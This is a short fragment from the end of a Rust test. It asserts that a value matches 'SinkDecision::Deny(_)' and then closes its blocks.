            SinkDecision::Deny(_)
        ));
    }
}
